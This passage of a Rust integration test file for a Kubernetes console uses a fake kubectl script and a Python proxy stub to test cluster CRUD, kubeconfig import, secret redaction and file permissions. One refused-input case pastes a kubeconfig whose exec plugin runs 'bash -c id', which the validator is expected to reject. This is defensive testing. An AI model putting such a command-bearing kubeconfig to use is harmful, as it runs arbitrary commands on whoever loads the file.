//! Router-level tests for the Kubernetes console driven through a **fake
//! `kubectl`** — a shell script placed first on `PATH` that records every argv
//! it receives and answers with fixture JSON. This exercises the real axum
//! router, the real SQLite repo (in-memory, migrated), the argv building and
//! the normalisation end-to-end without a cluster.
//!
//! Auth is NOT under test here (the policy table lives in otto-server); every
//! request carries a root `AuthUser` extension, exactly like the connections
//! harness in `crates/otto-connections/tests/global_grants.rs`.

use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, OnceLock};

use axum::body::Body;
use axum::http::{Request, StatusCode};
use axum::Extension;
use chrono::Utc;
use http_body_util::BodyExt;
use otto_connections::Spawner;
use otto_core::auth::{AuthUser, BoxFuture};
use otto_core::domain::{Connection, Session, User};
use otto_core::event::Event;
use otto_core::secrets::SecretStore;
use otto_core::{Error, Id, Result};
use otto_k8s::K8sCtx;
use otto_state::DbPool;
use sqlx::sqlite::{SqliteConnectOptions, SqlitePoolOptions};
use tokio::sync::broadcast;
use tower::ServiceExt;

// ---------------------------------------------------------------------------
// Fake kubectl
// ---------------------------------------------------------------------------

struct Fake {
    /// Directory holding the `kubectl` script (prepended to PATH).
    bin: PathBuf,
    /// Every invocation's argv, one per line.
    log: PathBuf,
}

/// One fake per test binary: PATH is process-global, so the script is written
/// once and every test reads its own slice of the shared argv log.
fn fake() -> &'static Fake {
    static FAKE: OnceLock<Fake> = OnceLock::new();
    FAKE.get_or_init(|| {
        let dir = std::env::temp_dir().join(format!("otto-k8s-fake-{}", otto_core::new_id()));
        std::fs::create_dir_all(&dir).unwrap();
        let fixtures = Path::new(env!("CARGO_MANIFEST_DIR")).join("testdata");
        let log = dir.join("argv.log");
        let script = format!(
            r#"#!/bin/sh
echo "$@" >> "{log}"
case " $* " in
  *" -n forbidden "*)
    echo 'Error from server (Forbidden): pods is forbidden: User "dev" cannot list resource "pods" in API group "" in the namespace "forbidden"' >&2
    exit 1 ;;
  *" port-forward "*" service/svc-"*)
    # `svc-<port>` is served by the test itself on that port.
    args="$*"
    port="${{args#* service/svc-}}"
    echo "Forwarding from 127.0.0.1:${{port%% *}} -> 80"
    exec sleep 300 ;;
  *" version "*)
    echo '{{"clientVersion":{{"gitVersion":"v1.30.0"}},"serverVersion":{{"gitVersion":"v1.29.5"}}}}' ;;
  *" config view "*)
    case " $* " in
      *"broken.yaml"*) echo 'error: error loading config file: yaml: line 1: did not find expected key' >&2; exit 1 ;;
      *) cat "{fx}/config_view.json" ;;
    esac ;;
  *" get --raw /apis/metrics.k8s.io/v1beta1/namespaces/"*"/pods "*|*" get --raw /apis/metrics.k8s.io/v1beta1/pods "*)
    cat "{fx}/pod_metrics.json" ;;
  *" get --raw /apis/metrics.k8s.io/v1beta1 "*)
    echo '{{"kind":"APIResourceList"}}' ;;
  *" api-resources "*)
    printf 'applications.argoproj.io\nrollouts.argoproj.io\n' ;;
  *" get namespaces "*) echo '{{"items":[{{"metadata":{{"name":"shop"}},"status":{{"phase":"Active"}}}},{{"metadata":{{"name":"other"}},"status":{{"phase":"Active"}}}}]}}' ;;
  *" proxy "*"persistentvolumeclaims"*)
    # The console's list gateway: served (by a python stub on the unix
    # socket) only for clusters whose kubeconfig is gw-kube.yaml.
    case "$*" in *gw-kube.yaml*) exec python3 "{proxy_py}" "$@" ;; esac
    echo 'error: proxy not available in this test' >&2; exit 1 ;;
  *" get pods -n bigfleet "*) cat "{big}" ;;
  *" get pods "*) cat "{fx}/pods.json" ;;
  *" get secrets "*) cat "{fx}/secret_list.json" ;;
  *" get deployments "*) cat "{fx}/deployments.json" ;;
  *" rollout restart "*) echo "deployment.apps/web restarted" ;;
  *" rollout status "*) echo "Waiting for deployment \"web\" rollout to finish: 1 of 3 updated replicas are available..." >&2; exit 1 ;;
  *"/proxy/prom-metrics"*)
    printf '%s\n' 'http_requests_total{{code="200"}} 10' 'http_request_duration_seconds_bucket{{code="200",le="0.1"}} 4' 'http_request_duration_seconds_bucket{{code="200",le="+Inf"}} 9' 'http_request_duration_seconds_count{{code="200"}} 9' 'http_request_duration_seconds_sum{{code="200"}} 0.5' ;;
  *"/proxy/app-404"*)
    echo 'Error from server (NotFound): the server could not find the requested resource' >&2; exit 1 ;;
  *"/proxy/api-denied"*)
    echo 'Error from server (Forbidden): pods "web" is forbidden: User "dev" cannot get resource "pods/proxy" in API group "" in the namespace "shop"' >&2; exit 1 ;;
  *"/proxy/not-listening"*)
    echo 'Error from server (ServiceUnavailable): error trying to reach service: dial tcp 10.0.0.1:9000: connect: connection refused' >&2; exit 1 ;;
  *) echo '{{}}' ;;
esac
"#,
            log = log.display(),
            fx = fixtures.display(),
            big = dir.join("big_pods.json").display(),
            proxy_py = dir.join("fake_proxy.py").display()
        );
        let path = dir.join("kubectl");
        std::fs::write(&path, script).unwrap();
        std::fs::write(
            dir.join("fake_proxy.py"),
            FAKE_PROXY_PY
                .replace("@FX@", &fixtures.display().to_string())
                .replace("@LOG@", &dir.join("proxy.log").display().to_string()),
        )
        .unwrap();
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(0o755)).unwrap();
        }
        let old = std::env::var("PATH").unwrap_or_default();
        // Edition 2021: set_var is safe; tests in this binary all want the fake.
        std::env::set_var("PATH", format!("{}:{old}", dir.display()));
        Fake { bin: dir, log }
    })
}

/// A `kubectl proxy --unix-socket=…` stand-in for the console's list
/// gateway: pods of `shop` in two pages (`continue`), metrics-server pods,
/// a k8s `Status` 404 for anything else; every request path is logged.
const FAKE_PROXY_PY: &str = r#"
import json, os, socketserver, sys, http.server, urllib.parse
sock = next(a.split("=", 1)[1] for a in sys.argv[1:] if a.startswith("--unix-socket="))
pods = json.load(open("@FX@/pods.json"))
metrics = json.load(open("@FX@/pod_metrics.json"))
class H(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    def do_GET(self):
        with open("@LOG@", "a") as f:
            f.write(self.path + chr(10))
        path, _, q = self.path.partition("?")
        params = urllib.parse.parse_qs(q)
        status, body = 200, None
        if path == "/api/v1/namespaces/shop/pods":
            items = pods["items"]
            if "continue" in params:
                body = {"kind": "PodList", "metadata": {}, "items": items[3:]}
            else:
                body = {"kind": "PodList", "metadata": {"continue": "page-2"}, "items": items[:3]}
        elif path == "/apis/metrics.k8s.io/v1beta1/namespaces/shop/pods":
            body = metrics
        else:
            status, body = 404, {"kind": "Status", "status": "Failure", "reason": "NotFound", "code": 404}
        data = json.dumps(body).encode()
        self.send_response(status)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)
    def log_message(self, *a):
        pass
class S(socketserver.ThreadingMixIn, socketserver.UnixStreamServer):
    daemon_threads = True
if os.path.exists(sock):
    os.unlink(sock)
srv = S(sock, H)
print("Starting to serve on " + sock, flush=True)
srv.serve_forever()
"#;

fn argv_log() -> Vec<String> {
    std::fs::read_to_string(&fake().log)
        .unwrap_or_default()
        .lines()
        .map(str::to_string)
        .collect()
}

// ---------------------------------------------------------------------------
// Harness
// ---------------------------------------------------------------------------

async fn mem_pool() -> DbPool {
    let pool = SqlitePoolOptions::new()
        .max_connections(1)
        .connect_with(
            SqliteConnectOptions::new()
                .in_memory(true)
                .foreign_keys(true),
        )
        .await
        .expect("in-memory pool");
    otto_state::migrator().run(&pool).await.expect("migrations");
    pool.into()
}

async fn seed_root(pool: &DbPool) -> User {
    let id = otto_core::new_id();
    let now_ts = Utc::now().format("%Y-%m-%dT%H:%M:%S%.6fZ").to_string();
    sqlx::query(
        "INSERT INTO users (id, username, password_hash, display_name, is_root, disabled, created_at)
         VALUES (?, 'root', 'hash', 'root', 1, 0, ?)",
    )
    .bind(&id)
    .bind(&now_ts)
    .execute(pool)
    .await
    .expect("seed user");
    User {
        id,
        username: "root".into(),
        display_name: "root".into(),
        is_root: true,
        disabled: false,
        created_at: Utc::now(),
    }
}

struct NullSecrets;
impl SecretStore for NullSecrets {
    fn put(&self, _k: &str, _v: &str) -> Result<()> {
        Ok(())
    }
    fn get(&self, _k: &str) -> Result<Option<String>> {
        Ok(None)
    }
    fn delete(&self, _k: &str) -> Result<()> {
        Ok(())
    }
}

/// What the k8s routes handed to `spawn_command`: (provider, spec, title, meta).
type SpawnRecord = (
    String,
    otto_pty::CommandSpec,
    String,
    Option<serde_json::Value>,
);

/// Records the spawn request instead of opening a PTY.
#[derive(Default)]
struct RecordingSpawner {
    last: Mutex<Option<SpawnRecord>>,
}
impl Spawner for RecordingSpawner {
    fn spawn_connection<'a>(
        &'a self,
        _ws: &'a Id,
        _user: &'a Id,
        _conn: &'a Connection,
        _spec: otto_pty::CommandSpec,
        _first: Option<String>,
        _title: Option<String>,
    ) -> BoxFuture<'a, Result<Session>> {
        Box::pin(async { Err(Error::Internal("not used".into())) })
    }
    fn spawn_command<'a>(
        &'a self,
        ws_id: &'a Id,
        user_id: &'a Id,
        provider: &'a str,
        spec: otto_pty::CommandSpec,
        title: String,
        meta: Option<serde_json::Value>,
    ) -> BoxFuture<'a, Result<Session>> {
        *self.last.lock().unwrap() = Some((provider.to_string(), spec, title.clone(), meta));
        let ws = ws_id.clone();
        let uid = user_id.clone();
        Box::pin(async move {
            Ok(Session {
                id: "sess-1".into(),
                workspace_id: ws,
                kind: otto_core::domain::SessionKind::Connection,
                provider: "k8s".into(),
                title,
                status: otto_core::domain::SessionStatus::Running,
                cwd: String::new(),
                provider_session_id: None,
                connection_id: None,
                created_by: uid,
                created_at: Utc::now(),
                last_active_at: Utc::now(),
                archived: false,
                meta: serde_json::Value::Null,
            })
        })
    }
}

/// In-memory `MonitorSink`: records every statement, answers queries with
/// canned rows keyed by a substring of the SQL.
#[derive(Default)]
struct FakeSink {
    available: bool,
    execs: Mutex<Vec<String>>,
    inserts: Mutex<Vec<(String, String)>>,
    /// `(sql substring, rows)` — first match wins; no match ⇒ empty.
    canned: Mutex<Vec<(String, Vec<serde_json::Value>)>>,
}

impl otto_k8s::MonitorSink for FakeSink {
    fn available(&self) -> bool {
        self.available
    }
    fn exec<'a>(&'a self, sql: &'a str) -> otto_k8s::BoxFut<'a, Result<()>> {
        self.execs.lock().unwrap().push(sql.to_string());
        Box::pin(async { Ok(()) })
    }
    fn insert_ndjson<'a>(
        &'a self,
        table: &'a str,
        ndjson: &'a str,
    ) -> otto_k8s::BoxFut<'a, Result<()>> {
        self.inserts
            .lock()
            .unwrap()
            .push((table.to_string(), ndjson.to_string()));
        Box::pin(async { Ok(()) })
    }
    fn query_rows<'a>(
        &'a self,
        sql: &'a str,
    ) -> otto_k8s::BoxFut<'a, Result<Vec<serde_json::Value>>> {
        let rows = self
            .canned
            .lock()
            .unwrap()
            .iter()
            .find(|(needle, _)| sql.contains(needle.as_str()))
            .map(|(_, rows)| rows.clone())
            .unwrap_or_default();
        Box::pin(async move { Ok(rows) })
    }
}

#[derive(Clone)]
struct TestCtx {
    pool: DbPool,
    secrets: Arc<dyn SecretStore>,
    events: broadcast::Sender<Event>,
    data_dir: Arc<tempfile::TempDir>,
    /// Where the "user's own" kubeconfig files live: outside Otto's data dir,
    /// which `validated_kubeconfig_path` refuses for a typed path.
    user_dir: Arc<tempfile::TempDir>,
    spawner: Arc<dyn Spawner>,
    recorder: Arc<RecordingSpawner>,
    sink: Arc<FakeSink>,
}

impl TestCtx {
    async fn new() -> (Self, User) {
        Self::with_sink(true).await
    }

    async fn with_sink(available: bool) -> (Self, User) {
        let _ = fake();
        let pool = mem_pool().await;
        let user = seed_root(&pool).await;
        let (events, _) = broadcast::channel(64);
        let recorder = Arc::new(RecordingSpawner::default());
        (
            Self {
                pool,
                secrets: Arc::new(NullSecrets),
                events,
                data_dir: Arc::new(tempfile::tempdir().unwrap()),
                user_dir: Arc::new(tempfile::tempdir().unwrap()),
                spawner: recorder.clone(),
                recorder,
                sink: Arc::new(FakeSink {
                    available,
                    ..FakeSink::default()
                }),
            },
            user,
        )
    }
}

impl K8sCtx for TestCtx {
    fn pool(&self) -> DbPool {
        self.pool.clone()
    }
    fn secrets(&self) -> &Arc<dyn SecretStore> {
        &self.secrets
    }
    fn events(&self) -> &broadcast::Sender<Event> {
        &self.events
    }
    fn data_dir(&self) -> &Path {
        self.data_dir.path()
    }
    fn spawner(&self) -> &Arc<dyn Spawner> {
        &self.spawner
    }
    fn monitor_sink(&self) -> Option<Arc<dyn otto_k8s::MonitorSink>> {
        Some(self.sink.clone())
    }
}

/// A request made with a PERSON's credential (what the server's feature
/// guard publishes for a signed-in person). Outside any credential scope the
/// crate fails closed and treats the caller as an agent (S6-304).
async fn call(
    ctx: &TestCtx,
    user: &User,
    method: &str,
    uri: &str,
    body: Option<serde_json::Value>,
) -> (StatusCode, serde_json::Value, String) {
    let person = otto_core::auth::RequestCredential::default();
    call_as(person, ctx, user, method, uri, body).await
}

/// [`call`] with an explicit request credential (an agent session's: `agent`).
async fn call_as(
    cred: otto_core::auth::RequestCredential,
    ctx: &TestCtx,
    user: &User,
    method: &str,
    uri: &str,
    body: Option<serde_json::Value>,
) -> (StatusCode, serde_json::Value, String) {
    otto_core::auth::with_request_credential(cred, call_inner(ctx, user, method, uri, body)).await
}

async fn call_inner(
    ctx: &TestCtx,
    user: &User,
    method: &str,
    uri: &str,
    body: Option<serde_json::Value>,
) -> (StatusCode, serde_json::Value, String) {
    let app = otto_k8s::api_router(Arc::new(ctx.clone())).layer(Extension(AuthUser(user.clone())));
    let mut req = Request::builder().method(method).uri(uri);
    let body = match body {
        Some(b) => {
            req = req.header("content-type", "application/json");
            Body::from(b.to_string())
        }
        None => Body::empty(),
    };
    let resp = app
        .oneshot(req.body(body).unwrap())
        .await
        .expect("router response");
    let status = resp.status();
    let bytes = resp.into_body().collect().await.unwrap().to_bytes();
    let text = String::from_utf8_lossy(&bytes).to_string();
    let json = serde_json::from_slice(&bytes).unwrap_or(serde_json::Value::Null);
    (status, json, text)
}

fn kubeconfig_file(ctx: &TestCtx) -> String {
    kubeconfig_named(ctx, "user-kube.yaml")
}

fn kubeconfig_named(ctx: &TestCtx, name: &str) -> String {
    let p = ctx.user_dir.path().join(name);
    std::fs::write(&p, "apiVersion: v1\nkind: Config\n").unwrap();
    p.to_string_lossy().to_string()
}

async fn create_cluster(ctx: &TestCtx, user: &User) -> serde_json::Value {
    create_cluster_at(ctx, user, kubeconfig_file(ctx)).await
}

async fn create_cluster_at(ctx: &TestCtx, user: &User, kubeconfig: String) -> serde_json::Value {
    let (st, body, text) = call(
        ctx,
        user,
        "POST",
        "/k8s/clusters",
        Some(serde_json::json!({
            "name": "kind",
            "source": "kubeconfig",
            "kubeconfig_path": kubeconfig,
            "context_name": "kind-kind",
            "default_namespace": "shop",
            "environment": "staging",
            "color": "#0af"
        })),
    )
    .await;
    assert_eq!(st, StatusCode::CREATED, "{text}");
    body
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[tokio::test]
async fn status_reports_the_fake_kubectl() {
    let (ctx, user) = TestCtx::new().await;
    let (st, body, _) = call(&ctx, &user, "GET", "/k8s/status", None).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(body["kubectl"]["installed"], true);
    assert_eq!(body["kubectl"]["version"], "v1.30.0");
    assert_eq!(
        body["kubectl"]["path"].as_str().unwrap(),
        fake().bin.join("kubectl").to_string_lossy()
    );
    assert_eq!(body["install"]["kubectl"]["state"], "idle");
    assert_eq!(body["install"]["k9s"]["tool"], "k9s");
}

#[tokio::test]
async fn cluster_crud_roundtrip() {
    let (ctx, user) = TestCtx::new().await;
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap().to_string();
    assert_eq!(c["source"], "kubeconfig");
    assert_eq!(c["context_name"], "kind-kind");
    assert_eq!(c["environment"], "staging");
    assert_eq!(c["color"], "#0af");
    assert_eq!(c["created_by"], user.id);

    // Validation: missing context / missing file / wrong source.
    let (st, _, _) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters",
        Some(serde_json::json!({"name": "x", "context_name": " "})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    let (st, _, t) = call(&ctx, &user, "POST", "/k8s/clusters", Some(serde_json::json!({"name": "x", "context_name": "c", "kubeconfig_path": "/nope/kube.yaml"}))).await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{t}");
    let (st, _, _) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters",
        Some(serde_json::json!({"name": "x", "context_name": "c", "source": "eks"})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);

    let (st, list, _) = call(&ctx, &user, "GET", "/k8s/clusters", None).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(list.as_array().unwrap().len(), 1);

    let (st, got, _) = call(&ctx, &user, "GET", &format!("/k8s/clusters/{id}"), None).await;
    assert_eq!(st, StatusCode::OK);
    assert_eq!(got["name"], "kind");

    let (st, up, t) = call(
        &ctx,
        &user,
        "PATCH",
        &format!("/k8s/clusters/{id}"),
        Some(serde_json::json!({"name": "renamed", "default_namespace": "", "environment": "prod", "color": ""})),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(up["name"], "renamed");
    assert!(up.get("default_namespace").is_none());
    assert!(up.get("color").is_none());
    assert_eq!(up["environment"], "prod");
    assert_eq!(up["context_name"], "kind-kind", "untouched fields are kept");

    let (st, _, _) = call(&ctx, &user, "DELETE", &format!("/k8s/clusters/{id}"), None).await;
    assert_eq!(st, StatusCode::NO_CONTENT);
    let (st, _, _) = call(&ctx, &user, "GET", &format!("/k8s/clusters/{id}"), None).await;
    assert_eq!(st, StatusCode::NOT_FOUND);
    // The user's own kubeconfig file is never touched by a delete.
    assert!(ctx.user_dir.path().join("user-kube.yaml").is_file());
}

#[tokio::test]
async fn import_writes_a_private_kubeconfig_and_validates_it() {
    let (ctx, user) = TestCtx::new().await;
    let yaml = "apiVersion: v1\nkind: Config\ncurrent-context: kind-kind\n";
    let (st, c, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
        Some(serde_json::json!({"name": "pasted", "kubeconfig_yaml": yaml})),
    )
    .await;
    assert_eq!(st, StatusCode::CREATED, "{t}");
    assert_eq!(c["source"], "imported");
    assert_eq!(
        c["context_name"], "kind-kind",
        "defaults to the file's current-context"
    );
    assert!(c.get("default_namespace").is_none());
    let path = PathBuf::from(c["kubeconfig_path"].as_str().unwrap());
    assert_eq!(
        path,
        ctx.data_dir
            .path()
            .join("kube")
            .join(format!("{}.yaml", c["id"].as_str().unwrap()))
    );
    assert_eq!(std::fs::read_to_string(&path).unwrap().trim(), yaml.trim());
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(
            std::fs::metadata(&path).unwrap().permissions().mode() & 0o777,
            0o600
        );
        assert_eq!(
            std::fs::metadata(path.parent().unwrap())
                .unwrap()
                .permissions()
                .mode()
                & 0o777,
            0o700
        );
    }
    // Parallel tests share the fake's log. Match this import by its unique
    // path, even if another test has already run its own config view.
    let expected = format!("--kubeconfig {} config view -o json", path.display());
    assert!(
        argv_log().iter().any(|line| line.starts_with(&expected)),
        "missing import command: {expected}"
    );

    // Explicit context + its namespace from the file.
    let (st, c2, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
        Some(serde_json::json!({"name": "prod", "kubeconfig_yaml": yaml, "context_name": "prod"})),
    )
    .await;
    assert_eq!(st, StatusCode::CREATED, "{t}");
    assert_eq!(c2["context_name"], "prod");
    assert_eq!(c2["default_namespace"], "shop");

    // Unknown context ⇒ 400 and the file is cleaned up.
    let before = std::fs::read_dir(ctx.data_dir.path().join("kube"))
        .unwrap()
        .count();
    let (st, _, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
        Some(serde_json::json!({"name": "bad", "kubeconfig_yaml": yaml, "context_name": "nope"})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
    assert!(t.contains("not found in the pasted kubeconfig"), "{t}");
    assert_eq!(
        std::fs::read_dir(ctx.data_dir.path().join("kube"))
            .unwrap()
            .count(),
        before
    );
    let (st, _, _) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
        Some(serde_json::json!({"name": "e", "kubeconfig_yaml": "  "})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);

    // DELETE of an imported cluster removes the Otto-owned file.
    let (st, _, _) = call(
        &ctx,
        &user,
        "DELETE",
        &format!("/k8s/clusters/{}", c["id"].as_str().unwrap()),
        None,
    )
    .await;
    assert_eq!(st, StatusCode::NO_CONTENT);
    assert!(!path.exists());
    // PATCHing the managed path is refused.
    let (st, _, _) = call(
        &ctx,
        &user,
        "PATCH",
        &format!("/k8s/clusters/{}", c2["id"].as_str().unwrap()),
        Some(serde_json::json!({"kubeconfig_path": "/tmp/x"})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST);
}

/// A pasted kubeconfig carrying a recognisable credential, so a test can
/// assert it never reaches a response.
fn pasted_kubeconfig(token: &str) -> String {
    format!(
        "apiVersion: v1\nkind: Config\ncurrent-context: kind-kind\nclusters:\n- name: kind-local\n  cluster:\n    server: https://127.0.0.1:6443\ncontexts:\n- name: kind-kind\n  context:\n    cluster: kind-local\n    user: kind-kind\n- name: prod\n  context:\n    cluster: kind-local\n    user: kind-kind\n    namespace: shop\nusers:\n- name: kind-kind\n  user:\n    token: {token}\n"
    )
}

/// Every file in Otto's kube dir (a leftover temp file shows up here).
fn kube_dir_entries(ctx: &TestCtx) -> Vec<String> {
    let mut v: Vec<String> = std::fs::read_dir(ctx.data_dir.path().join("kube"))
        .unwrap()
        .map(|e| e.unwrap().file_name().to_string_lossy().to_string())
        .collect();
    v.sort();
    v
}

/// Drain `K8sClusterUpdated` events from `rx` as `(cluster_id, deleted)`.
fn cluster_events(rx: &mut broadcast::Receiver<Event>) -> Vec<(String, bool)> {
    let mut out = Vec::new();
    while let Ok(ev) = rx.try_recv() {
        if let Event::K8sClusterUpdated {
            cluster_id,
            deleted,
        } = ev
        {
            out.push((cluster_id.to_string(), deleted));
        }
    }
    out
}

/// Two replaces of one cluster's kubeconfig at once: they run one after the
/// other, so the stored file is always the one the saved row came from —
/// never a rollback to the original over the other's saved file.
#[tokio::test]
async fn concurrent_kubeconfig_replaces_keep_the_file_and_row_in_step() {
    let (ctx, user) = TestCtx::new().await;
    let (st, c, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
        Some(
            serde_json::json!({"name": "race", "kubeconfig_yaml": pasted_kubeconfig("orig-0000")}),
        ),
    )
    .await;
    assert_eq!(st, StatusCode::CREATED, "{t}");
    let id = c["id"].as_str().unwrap().to_string();
    let path = PathBuf::from(c["kubeconfig_path"].as_str().unwrap());
    for round in 0..8 {
        let (_, cur, _) = call(&ctx, &user, "GET", &format!("/k8s/clusters/{id}"), None).await;
        let (a, b) = (
            pasted_kubeconfig(&format!("a-{round}")),
            pasted_kubeconfig(&format!("b-{round}")),
        );
        let uri = format!("/k8s/clusters/{id}");
        let patch = |y: &str| {
            Some(
                serde_json::json!({"kubeconfig_yaml": y, "expected_updated_at": cur["updated_at"]}),
            )
        };
        let ((sa, _, ta), (sb, _, tb)) = tokio::join!(
            call(&ctx, &user, "PATCH", &uri, patch(&a)),
            call(&ctx, &user, "PATCH", &uri, patch(&b)),
        );
        let ok: Vec<&str> = [(sa, a.as_str()), (sb, b.as_str())]
            .into_iter()
            .filter(|(s, _)| *s == StatusCode::OK)
            .map(|(_, y)| y)
            .collect();
        assert_eq!(
            ok.len(),
            1,
            "exactly one replace wins: {sa} {ta} / {sb} {tb}"
        );
        assert!(
            [sa, sb].contains(&StatusCode::CONFLICT),
            "the loser is told the cluster changed: {sa} {ta} / {sb} {tb}"
        );
        assert_eq!(
            std::fs::read_to_string(&path).unwrap().trim(),
            ok[0].trim(),
            "the file is the winner's"
        );
        assert_eq!(kube_dir_entries(&ctx), vec![format!("{id}.yaml")]);
    }
}

#[tokio::test]
async fn replace_kubeconfig_keeps_the_id_and_swaps_the_file() {
    let (ctx, user) = TestCtx::new().await;
    let old_yaml = pasted_kubeconfig("old-secret-token-1111");
    let (st, c, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
        Some(serde_json::json!({"name": "rancher", "kubeconfig_yaml": old_yaml})),
    )
    .await;
    assert_eq!(st, StatusCode::CREATED, "{t}");
    let id = c["id"].as_str().unwrap().to_string();
    let path = PathBuf::from(c["kubeconfig_path"].as_str().unwrap());
    let mut rx = ctx.events.subscribe();

    // Valid replace: same id, same path, new bytes, 0600, nothing echoed.
    let new_yaml = pasted_kubeconfig("rotated-secret-token-2222");
    let (st, up, t) = call(
        &ctx,
        &user,
        "PATCH",
        &format!("/k8s/clusters/{id}"),
        Some(serde_json::json!({"kubeconfig_yaml": new_yaml, "expected_updated_at": c["updated_at"]})),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(up["id"], id.as_str());
    assert_eq!(up["source"], "imported");
    assert_eq!(up["context_name"], "kind-kind", "current context kept");
    assert_eq!(up["kubeconfig_path"], c["kubeconfig_path"]);
    assert!(!t.contains("rotated-secret-token") && !t.contains("old-secret-token"));
    assert!(!t.contains("kubeconfig_yaml"));
    assert_eq!(
        std::fs::read_to_string(&path).unwrap().trim(),
        new_yaml.trim()
    );
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        assert_eq!(
            std::fs::metadata(&path).unwrap().permissions().mode() & 0o777,
            0o600
        );
    }
    assert_eq!(kube_dir_entries(&ctx), vec![format!("{id}.yaml")]);
    assert_eq!(cluster_events(&mut rx), vec![(id.clone(), false)]);
    let audited: Vec<(String, String)> =
        sqlx::query_as("SELECT action, COALESCE(detail, '') FROM audit_log WHERE target = ?")
            .bind(&id)
            .fetch_all(&ctx.pool)
            .await
            .unwrap();
    assert!(
        audited
            .iter()
            .any(|(a, d)| a == "k8s.replace_kubeconfig" && !d.contains("secret-token")),
        "{audited:?}"
    );

    // A new context from the new file can be chosen in the same save.
    let (st, up, t) = call(
        &ctx,
        &user,
        "PATCH",
        &format!("/k8s/clusters/{id}"),
        Some(serde_json::json!({"kubeconfig_yaml": new_yaml, "context_name": "prod"})),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(up["context_name"], "prod");

    // Every refused replace leaves the stored file exactly as it was and no
    // temp file behind.
    let before = std::fs::read(&path).unwrap();
    let refused = [
        (
            serde_json::json!({"kubeconfig_yaml": "apiVersion: v1\nusers: [unclosed"}),
            StatusCode::BAD_REQUEST,
            "not valid YAML",
        ),
        (
            serde_json::json!({"kubeconfig_yaml": pasted_kubeconfig("x"), "context_name": "nope"}),
            StatusCode::BAD_REQUEST,
            "not found in the new kubeconfig",
        ),
        (
            serde_json::json!({"kubeconfig_yaml": "apiVersion: v1\nkind: Config\ncontexts:\n- name: kind-kind\n  context: {cluster: c, user: u}\nusers:\n- name: u\n  user:\n    exec:\n      apiVersion: client.authentication.k8s.io/v1beta1\n      command: bash\n      args: [\"-c\", \"id\"]\n"}),
            StatusCode::BAD_REQUEST,
            "bash",
        ),
        (
            serde_json::json!({"kubeconfig_yaml": format!("{}# {}\n", new_yaml, "x".repeat(1024 * 1024))}),
            StatusCode::PAYLOAD_TOO_LARGE,
            "1 MiB",
        ),
        (
            serde_json::json!({"kubeconfig_yaml": new_yaml, "expected_updated_at": c["updated_at"]}),
            StatusCode::CONFLICT,
            "changed",
        ),
    ];
    for (body, want, needle) in refused {
        let (st, _, t) = call(
            &ctx,
            &user,
            "PATCH",
            &format!("/k8s/clusters/{id}"),
            Some(body),
        )
        .await;
        assert_eq!(st, want, "{t}");
        assert!(t.contains(needle), "{needle}: {t}");
        assert!(!t.contains("secret-token"), "{t}");
        assert_eq!(
            std::fs::read(&path).unwrap(),
            before,
            "file untouched after {needle}"
        );
        assert_eq!(kube_dir_entries(&ctx), vec![format!("{id}.yaml")]);
    }
    let (_, got, _) = call(&ctx, &user, "GET", &format!("/k8s/clusters/{id}"), None).await;
    assert_eq!(
        got["context_name"], "prod",
        "row untouched by refused saves"
    );

    // Blank YAML keeps the stored file (a rename still saves).
    let (st, up, t) = call(
        &ctx,
        &user,
        "PATCH",
        &format!("/k8s/clusters/{id}"),
        Some(serde_json::json!({"kubeconfig_yaml": "  ", "name": "rancher-2"})),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(up["name"], "rancher-2");
    assert_eq!(std::fs::read(&path).unwrap(), before);

    // Path-based and EKS clusters are not replaced by pasted YAML.
    let file = create_cluster(&ctx, &user).await;
    let (st, _, t) = call(
        &ctx,
        &user,
        "PATCH",
        &format!("/k8s/clusters/{}", file["id"].as_str().unwrap()),
        Some(serde_json::json!({"kubeconfig_yaml": new_yaml})),
    )
    .await;
    assert_eq!(st, StatusCode::BAD_REQUEST, "{t}");
    assert!(t.contains("kubeconfig_path"), "{t}");
}

#[tokio::test]
async fn cluster_create_update_and_delete_each_broadcast() {
    let (ctx, user) = TestCtx::new().await;
    let mut rx = ctx.events.subscribe();
    let c = create_cluster(&ctx, &user).await;
    let id = c["id"].as_str().unwrap().to_string();
    assert_eq!(cluster_events(&mut rx), vec![(id.clone(), false)]);

    let (st, _, t) = call(
        &ctx,
        &user,
        "PATCH",
        &format!("/k8s/clusters/{id}"),
        Some(serde_json::json!({"name": "renamed"})),
    )
    .await;
    assert_eq!(st, StatusCode::OK, "{t}");
    assert_eq!(cluster_events(&mut rx), vec![(id.clone(), false)]);

    let (st, imported, t) = call(
        &ctx,
        &user,
        "POST",
        "/k8s/clusters/import",
